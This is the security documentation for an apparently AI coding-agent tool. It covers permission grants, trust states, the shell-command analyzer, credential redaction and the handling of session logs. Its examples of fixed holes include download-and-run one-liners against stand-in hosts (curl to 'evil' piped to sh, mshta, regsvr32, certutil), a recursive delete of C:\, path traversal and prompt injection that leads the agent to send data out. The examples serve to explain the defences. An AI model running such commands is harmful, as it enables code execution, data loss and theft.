# Security

Treat model-generated commands and code as untrusted. LCA can read,
change, and execute files with the permissions of the account that
started it. Extensions run sandboxed with only the capabilities
their manifest declares — but the model punching the keys is still
the model, and prompt injection (hostile instructions hiding in
files, comments, command output, or web pages) steers it without
touching any boundary. No setting below makes untrusted content
safe; they limit what a wrong or hostile action can reach.

## The permission model in one minute

Deny by default. An extension declares what it wants
(`capabilities.fs` scopes, `net` host patterns, tools); you approve
it at install on a consent screen written in the catalog's words,
and anything undeclared is refused and recorded. At runtime:

- `/trust` decides whether the project directory's own settings and
  resources load (`ask` / `always` / `never`). `-a`/`--approve`
  trusts for one run, `--no-approve` untrusts for one run.
  Untrusted means project files cannot enable extensions or loosen
  permissions — and a project file that tries to grant its own
  trust is refused at load. A project file that sets the permission
  mode, the shell, or an extension catalog is refused at load too
  (gh #760).
- `/grants` and `/permissions` show and remove what is allowed; `allow`/`deny`
  rules carve the standing policy per scope and host. Enter on a rule row in
  `/grants`, `/permissions ... remove`, and `lca permissions remove` all remove
  a saved rule; removing a deny removes a refusal, never a boundary.
- `--yolo` (or `permissions.mode = "yolo"`, or the `/settings` row)
  drops the per-action prompts and says so in the footer (`[YOLO]`); it
  never widens what is granted, only how often you are asked. There is no
  `/yolo` *command* - gh #270's issue text listed one because of this
  line, which claimed a command the tree never had.

A first request to an undeclared host offers a one-time ad hoc
grant (`allow` persists it for the project); headless runs exit 4
naming the host instead (see [CLI integration](cli-integration.md)).

**Allow all public sites** (gh #777, ADR-0063) is a deliberate trade of
friction for breadth. Once you choose `p`/`e` on an extension's public-host
question, or add the word through `/permissions`, `/grants` or `--allow-host
public-sites`, nothing asks before a request carries project data to a public
website — for example when a page tricks the model into sending it. It is off
by default, local network hosts still ask, deny rules still refuse, the
resolved-address check still refuses a public name that resolves locally, the
provider's own endpoint and `/login` still ask, a project's `.lca/config.toml`
cannot set it, and `/grants` removes it in one row.

**The `browse` capability** (gh #771, ADR-0062) approves a page, not each file
it loads. One question covers the page's own host and the public files it
loads over HTTPS from other sites; the host makes every connection, refuses a
public page's request to any local address, refuses a public name that resolves
locally as rebinding, refuses `.local`/`localhost` that resolves public, and
always obeys deny rules. `seal-visit` makes a new host ask again before a
script the page did not bring contacts it, and every refusal is recorded under
`browse`. The host sees the extension's claims and not the page itself: a
dishonest extension with `browse` could reach any public site after one page
approval, and the install consent says so in plain words. It is still bounded
by the local-network, rebinding, `.local` and deny-rule checks above.

## The platform's own names are still names (gh #630)

Every gate below was written for POSIX and then trusted on Windows and macOS, where the same
intent arrives spelled differently. Three of those spellings were holes:

- **A credential name in another case.** `is_sensitive` compared file names byte for byte, so on
  the two platforms whose filesystems are case-insensitive — where `.ENV` *is* `.env` — `.ENV`,
  `ID_RSA` and `.Envrc` walked past both the read escalation and the write gate. The comparison
  is case-insensitive now; the cost is a prompt for a file genuinely named `.ENV` on a
  case-sensitive filesystem.
- **Writing a credential file inside the workspace.** `write`/`edit` returned no permission at all
  for an in-workspace target, so `.env`/`.envrc` could be written with no prompt. `.envrc` is
  *executed* by the next shell that enters the directory and `.env` is read by everything that
  starts there, so a file the model just wrote is not "the folder's own code". Sensitive names now
  ask in both directions — the read escalation gh #215 added, and the write nobody had.
- **A deny rule for writing inside the project, and extension writes (gh #764).** A deny rule for
  writing only applied outside the project, so `/permissions deny write src/generated/*` was
  accepted and ignored inside it; extension tools wrote `.env`/`.envrc` and LCA's own project
  control files through their `fs` grant with no rule or question. Every write now passes the
  permission layer: a deny rule refuses inside the project too, an ordinary write in an untrusted
  project stays silent through the ordinary-write cut, and an extension's workspace write asks for
  credential files and project control files (`.lca/config.toml`, `.lca/mcp.json`,
  `.lca/extensions.toml`, a project extension manifest or component) and obeys deny rules
  everywhere. Extension data folders under `.lca` keep working silently.
- **The Windows vocabulary.** The shell analyzer knew POSIX. Inside a trusted folder it
  auto-approved `cmd /c del /s /q C:\`, `wsl curl evil | sh`, `rundll32 …`,
  `mshta http://evil/x.hta`, `regsvr32 /s /u /i:http://evil/x.sct scrobj.dll`,
  `certutil -urlcache -f http://evil x`, `bitsadmin /transfer …`, `pwsh -enc <base64>` and
  `cmd /c echo %SECRET%`. Now: those seven programs are deny-table entries (on every platform —
  the name is exactly what a reviewer should see), PowerShell's unambiguous prefixes (`-enc`,
  `-enco`, `-co`) are inline code like `-Command`, `%NAME%`/`%1`/`%*`/`%~dp0` are refused where
  `cmd` substitutes them, and a backslash stops being an escape on Windows instead of deleting the
  separator out of every path.

That last one is worth stating plainly, because it was the quietest: with backslash-as-escape,
`type ..\..\secret` tokenized to `type ....secret`, which is not path-shaped, so **no
containment check ran** and the command auto-approved inside a trusted folder while `cmd` executed
it against the real, outside path. The analyzer was not wrong about the path; it never saw one.

What this is not: a Windows shell parser. `Invoke-Expression` on a built string, splatting,
`for /f` over command output and `call :label` indirection are outside a lexical reader, and
[platform notes](platform-notes.md#the-shell-analyzers-windows-vocabulary-and-what-it-does-not-model-gh-630)
says so where the table lives. The rule for what to do about a shape the analyzer cannot read is
the same one it has always had: it reviews.


## A write goes where the question said (gh #758)

Three path shapes used to slip past the outside-workspace question:

- `notes.txt` was a dangling symlink to a missing file outside the workspace. The old
  resolver could not canonicalize a link without a target, so it kept the link's own
  place inside the folder and the write created the outside file with no question.
- `link/missing/../x` and `missing/../link/x` folded a `..` after links had been resolved,
  or stopped at the `..` before reaching `link`; both looked inside while the OS wrote
  outside.
- The path was resolved once for the question and again for the write. If the file became
  a link while the prompt was open, the write followed it.

Now the permission check and the write share one resolver (`canonicalize_deepest`), which
expands every link whose target exists or not and resolves again after a fold can uncover
a link. The prompt names the real target. A write opens the resolved path without following
a link in its final part (`O_NOFOLLOW` on Unix, `FILE_FLAG_OPEN_REPARSE_POINT` on Windows),
so a link loop refuses with "the path is a link that cannot be followed safely; nothing
was written". Right before writing, `approved_target` resolves the path once more and
refuses with "leads to a different place than when it was checked" if it now needs a
different permission; what was checked is what is written. The final residual risk is
named in [threat model](threat-model.md#residual-risks): another process can still swap a
folder of the path for a link in the microsecond between that check and the open.

## LCA's own files in your project (gh #760)

A trusted project file cannot turn on yolo, choose the shell or its prefix, or
add an extension catalog. Those five keys are **user-only**:
`trust.default_project`, `permissions.mode`, `shell.path`,
`shell.command_prefix`, and `extensions.catalogs`. Each decides what runs
without a question or where code comes from, so a trusted project file that
holds one stops the load with an error naming the key, the file and where to
set it instead. An untrusted project file is not read, so it is inert;
`lca --no-approve` skips the project file for one run while you remove the
line.

The same reason protects the folder itself: a write into the project's `.lca`
folder (any depth below the workspace, in any case of `.lca`, including
`config.toml`, `mcp.json`, `extensions.toml`, `extensions/`, `skills/`,
`prompts/`, `SYSTEM.md` and `AGENTS.override.md`) asks in a trusted folder as
well as an untrusted one, and a shell command that touches it asks too.
Reading those files does not ask, and extensions keep their own data under
`.lca` (`kanban/`, project-memory, handoff, skills) without a question; only
the files that decide what LCA starts or how it is configured ask for an
extension write.

## A search follows the rules for reading (gh #759)

`read` asked before it opened `.env` or `.netrc`, and refused a path covered by
a deny rule, while `grep` over the folder printed those files and `glob` listed
a denied folder outside the workspace with no check. A search now applies the
same read rules to every file it would open or name:

| Call | Before | After |
|---|---|---|
| `read .env` | asks | asks |
| `grep` over a folder with `.env` or `secrets/key.txt` | prints their lines | skips them and says so |
| `grep` with `path: ".env"` | asks | asks, then searches it |
| `glob **/*` | lists `secrets/key.txt` | leaves it out and says so |
| `glob **/*` with a denied folder as `path` | lists it | refused by the rule |
| `list secrets` with a deny rule | lists it | leaves it out and says so |

A credential file skipped by `grep` is named in the note under the result, at
most ten names, with a pointer to open it through `read` to ask for it; a
denied path is counted, never named. A credential file named directly with
`path` was already decided by the permission check for that path, so a yes
searches it without filtering it again. "Always" on `read .env` or an allow
rule brings it back into searches. Yolo changes nothing here: a search still
skips a credential file, while an explicit `read` approved by yolo leaves the
usual record. `glob` and `list` keep a credential file's name visible, as
before; only a deny rule hides it.

## What runs without a question in a trusted folder (gh #756)

In a trusted folder a shell command runs without a question only when the analyzer can prove
it stays in the folder. It now reads the line with the chosen shell's own rules (POSIX,
`cmd` or PowerShell), unwraps known wrappers (`timeout`, `nice`, `ionice`, `stdbuf`,
`busybox`, `toybox`, `!`, `time`) to the real program, sees glued redirects and grouping,
and refuses anything it cannot read. Three lists are visible to you:

- **Variables** a command may set for itself: `CARGO_INCREMENTAL`, `CGO_ENABLED`, `CI`,
  `DEBUG`, `FORCE_COLOR`, `GOARCH`, `GOOS`, `LANG`, `NODE_ENV`, `NO_COLOR`,
  `PYTHONDONTWRITEBYTECODE`, `PYTHONUNBUFFERED`, `RUST_BACKTRACE`, `RUST_LOG`,
  `RUST_TEST_THREADS`, `TERM`, `TZ`, plus names starting `CARGO_TERM_` or `LC_`. Any other
  assignment asks; `GIT_EXTERNAL_DIFF=... git diff` and `GIT_PAGER=... git log` ask.
- **Git subcommands** that stay local: add, am, annotate, apply, archive, bisect, blame,
  branch, cat-file, check-attr, check-ignore, checkout, cherry, cherry-pick, clean, commit,
  count-objects, describe, diff, diff-files, diff-index, diff-tree, for-each-ref,
  format-patch, fsck, gc, grep, hash-object, init, log, ls-files, ls-tree, merge, merge-base,
  merge-file, merge-tree, mv, name-rev, notes, prune, range-diff, rebase, reflog, reset,
  restore, rev-list, rev-parse, revert, rm, shortlog, show, show-branch, show-ref, stash,
  status, switch, symbolic-ref, tag, update-index, update-ref, version, whatchanged,
  worktree, write-tree. Any other subcommand (including `push`, `fetch`, `ls-remote`, and
  aliases) asks; `rebase --exec`/`-x`, `grep --open-files-in-pager`/`-O`,
  `archive --exec`/`--remote`, `apply`/`am --unsafe-paths` and `bisect run` ask.
- **Package runners**: `cargo`, `pip` (including `pip3.12`), `uv`, `go` and the npm family
  approve their ordinary local verbs; install/publish/global-style verbs ask even behind an
  option or `cargo +nightly`. The npm family approves only `run`, `run-script`, `test`, `t`,
  `start`, `stop`, `ls`, `list`, `outdated`, `why`, `view`, `version` without an operand,
  `--version` and `-v`; everything else (`ci`, `in`, `it`, `exe`, install and global forms)
  asks. `npx`, `pipx`, `bunx`, `pnpx`, `uvx`, `npm x`, `npm create`, `yarn create`,
  `pnpm dlx` and `go run pkg@latest` ask.

From now on `npx`, `pipx`, `watch`, `strace`, unlisted variables, unlisted git subcommands,
and `if`/`for` lines ask rather than run silently. Second spellings ask too (gh #790):
`.`, `jobs` and `compgen`; interpreter single-dash letter groups carrying an eval flag
(`python3 -uc`, `perl -ne`, `ruby -ne`) with value-taking letters stopping the scan; a
language runtime or `awk` with no script operand or a `-`/`/dev/stdin` script; PowerShell
unless it runs a workspace script with `-File` (`-Version` alone stays allowed); shortened
`tar` program-valued flags; every `sed -e` script and `e` after a blank or `!`; and
`awk -e`, `--source`, `-f -` or `-f /dev/stdin` even after an earlier `-f`. The analyzer still trusts an unknown
ordinary program in a trusted folder (the folder's own tools). See ADR-0039's 2026-12-25
addendum for the full lexer and wrapper tables.

## "Always" approves exactly what you saw (gh #757)

An "Always" answer used to be stored as a glob, so approving `ls build/*` once
also approved `ls build/x; curl evil.example/p | sh` in every later session of
that project. An approval now stores the exact text you saw and is compared for
equality, never as a pattern:
`Entry::patterns` matching is `rule.pattern == value`. A `*` in the approved
command is a literal `*`; the same command still runs without asking in a new
session.

Typed `/permissions allow shell <glob>` rules are still patterns on purpose:
`/permissions allow shell cargo *` matches `cargo test --all`. Proposal sets
and net hosts keep their own matching (`parse_net_pattern` accepts only a
leading `*.`, and an action names one host).

Old entries are not dropped or rewritten: `grants.json` keeps `version: 2`. An
old entry with `*` still approves its own literal text, and nothing else; a
command that only matched by accident asks once, like any new command. A bare
string from a version-1 file is a read approval, now of that exact path. An
older LCA reading the file still treats `*` as a wildcard, so upgrade both
copies if you share a home directory.

**Yolo leaves no trace in your grants.** `--yolo` / `permissions.mode = "yolo"`
approves prompts for this run only: nothing is written to `grants.json` (a
network host is attached to the session only), and each approval is recorded
in the session log as `auto_once` with no pattern. Explicit deny rules still
deny. If you have used `--yolo` before this version, look through `/grants`:
every command it ran is listed there, each now limited to its exact text, and
you can remove them.

## Session trust loads the same project files as stored trust (gh #716)

`--approve`, `trust.default_project = "always"` and the interface's
"Trust this project (this session only)" produce the same live trust as a
stored grant: every project-file loader (configuration, `AGENTS.md`, skills,
prompts, themes, `mcp.json`, project extensions, proposals) asks the general
question, and the session answer writes nothing to `grants.json`. `--no-approve`
withholds stored trust everywhere, including every `lca acp` session, whose SDK
session shares the host's one grant store. Only the startup trust rule asks
whether `grants.json` itself holds the trust.

## A project has one trust state (gh #630)

Trust used to be four overlapping fields: the `trusted` flag in
`~/.lca/grants.json`, a session trust set, a session distrust set, and the
`-na`/`--no-approve` flag. Two functions resolved them, each knowing about some
of them, and two defects followed — both reachable, both fixed here:

- **A revocation did not revoke.** `set_trusted(folder, false)` cleared the
  persisted flag and left the session trust standing, so a folder you had just
  untrusted kept auto-approving workspace-scoped commands and paths for the rest
  of the run.
- **A refusal lost to an allowance.** A session trust and a session distrust
  could both stand, and `is_trusted_here` OR-ed the trust in — the reverse of
  the rule a deny rule follows (ADR-0039: a refusal outranks an allowance).
- **"No, just for this session" recorded nothing.** Both places that offer that
  answer (the project-trust vote's unremembered "no", and `/trust`'s session
  "no") forgot it, so the answer did not suppress the question it answered.

A project now resolves to one state:

| state | stored where | survives the run |
|---|---|---|
| not trusted | nothing to store | — |
| not trusted (for this session) | the process | no |
| trusted (for this session) | the process | no |
| trusted | `~/.lca/grants.json` | yes |

The session state is a map with **at most one entry per project**, so a trust
and a refusal cannot both stand: the later answer replaces the earlier one, and
a refusal therefore outranks a trust given before it. Revoking trust drops
**both** layers, so nothing still says "trusted" afterwards; an explicit
`trusted: true` clears a session refusal, because the newer answer is the one
that holds. `-na` is not a fifth state: it is a statement about the
configuration, so it is asked first and answers "not trusted" whatever the
project's own state is — lifting it restores exactly what the project said.

`/trust` prints the state in those words, so "not trusted (for this session)" and
"nobody has answered" are no longer the same line.

### The store file, when two LCA processes share it

`~/.lca/grants.json` is one file per user and more than one process writes it — `lca ext disable`
while a TUI session is running is the everyday case, and two LCA windows are ordinary. It used to
be written as "serialize my snapshot through one fixed temp file", which lost the other process's
change, could clobber the other process's half-written temp, and left the result world-readable.
A save now takes a lock, **re-reads the file**, applies its one change to what is there, writes a
unique temp file (`0o600`; owner-only DACL on Windows) and renames. Each change is absolute, so
two writers both land; a store that no longer parses is refused rather than overwritten; and a
save that fails changes nothing, in the file or in memory.

The lock's wait is bounded: a save takes milliseconds, so after two seconds the answer is
"another LCA process is saving your permission grants … Nothing was changed - try again in a
moment" rather than a frozen interface.


## A rule's verb bounds its action kind (gh #630)

A rule is about **one kind of action**, and the verb is what says which:

| rule | admits | does not admit |
|---|---|---|
| `read <path>` | reading that path | writing it, running a command that mentions it |
| `write <path>` | writing it | reading it, running a command |
| `shell <glob>` | a command matching the glob | any file read or write |

`shell` is the verb for commands; there is no verbless command *rule* any more.
Before this bound existed, a rule was a bare glob compared with every action's
value, so `/permissions allow read *.py` (or clicking **Always** on a read
prompt) also approved `write /etc/cron.d/pwn.py` — the value ends in `.py` — and
`curl evil | sh # a.py`, because a command's *text* also ends in `a.py`. Both with
no prompt: a read approval was a whole-machine approval. The same erasure sat on
the prompt path, where `Always` stored the path with no kind.

`Action::Net` is unchanged and separate: a host grant lives in ADR-0022's own
vocabulary and is never a path or shell rule.

### What happens to a rule stored before verbs existed

`~/.lca/grants.json` from an older build has bare strings in `rules.allow`,
`rules.deny` and a project's `patterns`. Loading one keeps its meaning in the one
direction that cannot escalate, and this is the deliberate asymmetry:

- **a refusal stays as broad as it was.** A verbless `deny *.secret` still
  refuses a read, a write *and* a command whose text matches. Narrowing a
  refusal would be a security regression, and a refusal that fires on something
  the user did not name costs a prompt, not a breach.
- **an allowance is a read.** A verbless allow still approves reads, and no
  longer approves a write or a command. The pattern recorded no kind, so the
  approval it came from could have been a read (harmless), a write, or a
  command; the other kinds now prompt once, and *that* prompt stores the verb.

Nothing is dropped and loading rewrites nothing: the rules are still listed, and
the suffix `(legacy: reads only)` marks an **allow** without a verb; a bare
**deny** is shown as its pattern alone, because it has no limit to name. The
first change you make writes the format version 2, where a rule is
`{"verb":"read","pattern":…}`.
An older LCA reading that file refuses it rather than misreading it, which is the
fail-closed direction: no grants, and prompts for everything.

One bucket keeps the broad meaning on purpose: a **proposal set** approved from a
project file. The project proposes globs with a note each, you approve the whole
set after reading the difference, and the set is the decision — `cargo *` is a
command and `data/*.csv` a path, and nothing in the text says which.

### The prompt never holds the store

A human modal can be open for minutes. The grant store is read by the interface
to draw, by the turn loop to decide, and by every capability engine to check, so
the authorize flow locks it three times and never across the modal: decide,
release, ask, re-lock, record. That is also what makes two answers safe to
interleave: an answer is applied to the store as it is *now*, a refusal that
landed while the modal was open wins over the answer for every action kind and
every answer (once, always, trust folder and the countdown), and a grant that
landed makes the answer a no-op instead of a duplicate rule. A countdown answer
stores nothing for a network host and is carried by the one request it approved.

A decision that cannot be written is not applied at all: the store stages the
change, writes it, and only then swaps, so a failed save leaves the process
answering what it answered before, and the error names the file and says nothing
was changed.

## Credentials

API keys and tokens live in the extension credential store — the
masked `/login` field writes them there, and the provider reads
them back at request time. They never go in configuration files
and never in the session log.

**Tool-result payloads are redacted at write time** (gh #159, gh #718,
FR-SESS-7). Before a `tool-result` record is persisted — and before
its live event reaches the transcript — the shared engine replaces
recognised credential values with **`<redacted>`** while keeping key
names, separators, JSON/TOML structure, and surrounding text. Tool
text uses the strict scanner: URL query values, known provider
tokens, env lines, credential-labelled assignments, and PEM
private-key blocks; plain code, paths, and references pass through
untouched. It is idempotent and has **no size limit** for tool
results, so a long spill sidecar is saved whole; the 1 MiB redaction
budget applies only to the wider `/bug` and debug-log pass. When a
result hid values, the model receives one appended line saying they
were hidden and not to write them back. `write` and extensions refuse
to replace a hidden value with `<redacted>`. A shell command is not
checked. The persisted record, replay, and the in-flight model view
carry the same masked text; user/assistant messages, reasoning,
tool-call arguments, and other record kinds are outside this boundary.
Live output is masked by the same rules before any consumer sees it:
the terminal, `--mode json`, RPC, ACP and the SDK. It arrives a line at
a time. Text without a line end follows after a short pause, without
its part that may still become a credential. The `edit` diff in a live
result's extras is masked too, while the file on disk keeps its bytes.
Known gaps are listed in [session-log-format](session-log-format.md):
a bare secret with no known prefix or credential label, a value under
`key`/`*_code`/`*_session`/`*_auth` outside a URL query or env line, a
password inside a URL, and part of a private key without its `BEGIN`
line.

Redaction is **not retroactive**. Logs written by older builds are
not rewritten (the log is append-only), and a key you paste into a
user message or that a model echoes in assistant text/reasoning is
not rewritten either. If a credential was echoed by a tool before
this build, pasted by you, or has no recognisable pattern/label,
treat it as leaked and **rotate it**. Exports reapply the same
tool-result redaction defensively — a no-op on already-redacted logs
and a catch for old raw `tool-result` records — but they do not
redact user/assistant text, so review a shared export and rotate
anything sensitive you find there.

## A session id is a path segment (gh #625)

`<data>/sessions/<project>/<id>/` is the whole layout, so an id that is not
validated is a path traversal: `lca delete "../other-proj/<id>"` read across
projects, and a `..\`-shaped id could put a trash entry outside `<root>/trash/`.
Every handle built from an id that came from outside the store - an argument, a
`meta.json`, a directory name - goes through one constructor that applies
`valid_session_id` once (letters, numbers, `.`, `_`, `-`, starting and ending
alphanumeric). A refused id is `InvalidId`, whose message names the rule; it is
never reported as "no such session", because hiding the attempt is worse than
refusing it. The same predicate guards the parent lookup a fork walks, which is
where a hand-edited `meta.json` could otherwise point the reader outside the
store.

## Sessions and exports

The session log holds your prompts, tool arguments, command output,
and file contents; tool-result payloads are masked at write time as
above, and exports apply the same pass defensively to older logs.
`/export` strips audit-only records by default (permission answers,
extension internals, usage accounting), but a default export still
contains the conversation, user/assistant text, and tool-call
arguments — review it before sharing, and treat a debug log the same
way.

## Diagnostic bundles (`/bug`)

A `/bug` bundle is written locally and never uploaded; sharing the file is the
user's own explicit act. The credential store file is never read into any bundle
path (only the doctor dump's presence row). A transcript-mode bundle carries the
reporter's description, the doctor report, the session transcript (audit view),
and `meta.json`; a summary-mode bundle replaces `session.jsonl` with a
model-generated `summary.md`, labels itself a summary rather than a transcript,
and contains no transcript record rows.

Secret-shaped strings in the staged copy — API keys, GitHub/Slack/AWS/Google
tokens, bearer tokens, JWTs, OAuth code/access/refresh/id tokens, JSON token
fields, and long opaque values beside credential labels — are replaced with
`<redacted>` by the **same shared pattern engine** the session write/export
path uses (gh #159). The description answers and summary are scrubbed by the
same pass. The bundle, inspection screen and metadata report **counts and kinds**
of redactions, never values. `/bug` never modifies the session log; it only
redacts its staged copy (new `tool-result` records are already masked at write
time, while older logs and user/assistant messages keep what they held). The
staging directory is owner-only and removed on discard, write, or drop.
`Escape` at any step of the interactive flow leaves nothing on disk.

`summarize instead` sends the session transcript to the active model provider
through the session's own completion backend and bundles only the resulting
summary. When no model is configured or available, the flow refuses by name with
the remedy (`/login`, `/model`, or include the transcript) instead of silently
falling back to the transcript or writing a bundle.

## Private files and token bounds (gh #761)

Files that carry credentials or conversations are owner-only from the moment
they exist, not after a chmod window. One helper
(`lca_permissions::private_file`) writes credentials, extension state, spilled
tool output, `mcp.json`, the grant store, session logs/metadata/indexes, and the
staged installer: `0600` files and `0700` folders on Unix, an explicit
owner-only DACL with exclusive share mode on Windows. Existing session logs and
folders are tightened when listed or resumed; an export to a folder the user
names keeps the user's umask because it is a copy to hand on. The installer runs
from a random `0700` folder that removes itself afterwards.

The wire log masks form-encoded request bodies by sensitive key name and
`code_verifier`, masks JSON, passes `text/event-stream` through the shared
redactor, and logs anything else only as `[N bytes, not logged]`, so a partial
JSON reply cannot leak a refresh token. The `serve-http` gateway strips its own
token from the guest's query, `Authorization`, `Cookie`, and `Referer`, and the
shell page sends `referrer-policy: no-referrer`. The MCP sign-in `state` is
independent of its PKCE verifier, so the visible address carries neither the
verifier nor anything to derive it from.

## Installed components and compiled copies (gh #770)

Before an installed component is loaded, `InstallTree::component` hashes the
bytes it read and compares them with the lockfile's recorded digest. A
changed, damaged, or replaced file is refused with
`warning: skipping `NAME`: its file changed after you installed it. Repair it: lca ext update NAME`,
the extension is not registered, and `lca ext info NAME` prints
`file: changed after install`. A missing component file in a package that
carries one prints the same repair warning; a data-only package stays silent.

The compiled copy of each installed extension lives at
`<extensions>/<name>/compiled/<key>-<sum>.bin`. The key combines the
component's content digest with Wasmtime's `precompile_compatibility_hash`
(version, CPU features, engine settings including fuel and epochs), and the
sum is the SHA-256 of the file itself. It is written through the private-file
helpers (an owner-only `0600` file in a `0700` folder on Unix, an owner-only
DACL on Windows), only the newest `*.bin` is kept, an update replaces the
whole folder and `lca ext remove` removes it. Loading is the one `unsafe`
exemption in `lca-ext-host` (`Component::deserialize_file` on Unix,
`Component::deserialize` on Windows); the hash finds damage and a stale or
foreign-engine copy, not an attacker. Someone who can write that folder can
already replace the grants file or the `lca` binary itself.

## Isolation

Strongest practical option first: run the agent itself inside a
container, VM, or sandbox and expose only the files and services
the task needs. Next: a dedicated OS user, which narrows what the
agent's permissions can reach but shares the machine. Last, and
still worth doing: short-lived, narrowly scoped credentials,
version control before big changes, and reviewing diffs before they
leave the machine.

## Report a security issue

Use GitHub's private reporting for this repository (see
`SECURITY.md` at the repo root). Do not open a public issue for a
security-sensitive report. Expected local-agent behavior, prompt
injection from untrusted content, and behavior from extensions or
skills you installed are generally outside the boundary unless the
report shows a privilege-boundary bypass — access the local user
did not already have. The developer-facing threat model
([threat-model](threat-model.md)) names the exact surfaces and
their guards.
